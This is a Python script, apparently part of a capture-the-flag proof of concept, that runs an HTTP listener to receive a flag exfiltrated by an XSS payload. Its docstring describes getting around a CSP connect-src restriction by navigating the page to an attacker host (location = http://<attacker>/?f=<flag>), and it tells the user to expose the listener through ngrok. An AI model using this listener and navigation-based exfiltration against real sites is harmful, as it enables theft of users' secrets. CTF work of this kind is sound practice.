#!/usr/bin/env python3
"""
Exfil listener for the CTF PoC.

The XSS payload exfiltrates the flag via a TOP-LEVEL NAVIGATION
(location = http://<attacker>/?f=<flag>), because CSP `connect-src 'self'`
blocks fetch/XHR/img/beacon to any external origin. Navigation is the only
channel left, so we just log the incoming query string.

Run:
    python3 listener.py 0.0.0.0 8000
Then expose it to the bot (public IP / ngrok / same docker network).
"""
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs, unquote


class H(BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        if 'f' in q:
            flag = unquote(q['f'][0])
            print("\n" + "=" * 60, flush=True)
            print("[+] FLAG RECEIVED:", flag, flush=True)
            print("=" * 60 + "\n", flush=True)
        else:
            print("[hit]", self.path, flush=True)
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'ok')

    def log_message(self, *a):
        pass


if __name__ == '__main__':
    host = sys.argv[1] if len(sys.argv) > 1 else '0.0.0.0'
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 8000
    print(f"[*] Listening on http://{host}:{port}  (waiting for flag...)")
    HTTPServer((host, port), H).serve_forever()
